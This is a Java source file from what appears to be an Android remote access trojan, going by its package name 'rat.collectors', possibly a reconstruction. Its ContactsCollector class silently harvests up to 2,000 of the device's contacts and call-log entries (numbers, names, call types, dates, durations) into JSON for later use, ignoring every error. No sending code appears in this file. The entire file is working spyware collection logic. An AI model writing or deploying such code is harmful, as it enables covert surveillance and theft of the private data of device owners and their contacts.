package com.reconstruction.rat.collectors;

import android.content.Context;
import android.database.Cursor;
import android.provider.CallLog;
import android.provider.ContactsContract;

import org.json.JSONArray;
import org.json.JSONObject;

public final class ContactsCollector {

    private static final int LIMIT = 2000;

    private ContactsCollector() {
    }

    public static JSONArray contacts(Context context) {
        JSONArray array = new JSONArray();
        Cursor cursor = null;
        try {
            cursor = context.getContentResolver().query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{
                            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER
                    },
                    null, null,
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC LIMIT " + LIMIT);

            if (cursor == null) {
                return array;
            }
            while (cursor.moveToNext()) {
                JSONObject item = new JSONObject();
                item.put("name", safe(cursor.getString(0)));
                item.put("number", safe(cursor.getString(1)));
                array.put(item);
            }
        } catch (Exception ignored) {
        } finally {
            if (cursor != null) {
                cursor.close();
            }
        }
        return array;
    }

    public static JSONArray calls(Context context) {
        JSONArray array = new JSONArray();
        Cursor cursor = null;
        try {
            cursor = context.getContentResolver().query(
                    CallLog.Calls.CONTENT_URI,
                    new String[]{
                            CallLog.Calls.NUMBER,
                            CallLog.Calls.TYPE,
                            CallLog.Calls.DATE,
                            CallLog.Calls.DURATION,
                            CallLog.Calls.CACHED_NAME
                    },
                    null, null,
                    CallLog.Calls.DATE + " DESC LIMIT " + LIMIT);

            if (cursor == null) {
                return array;
            }
            while (cursor.moveToNext()) {
                JSONObject item = new JSONObject();
                item.put("number", safe(cursor.getString(0)));
                item.put("type", cursor.getInt(1));
                item.put("date", cursor.getLong(2));
                item.put("duration", cursor.getLong(3));
                item.put("name", safe(cursor.getString(4)));
                array.put(item);
            }
        } catch (Exception ignored) {
        } finally {
            if (cursor != null) {
                cursor.close();
            }
        }
        return array;
    }

    private static String safe(String value) {
        return value == null ? "" : value;
    }
}
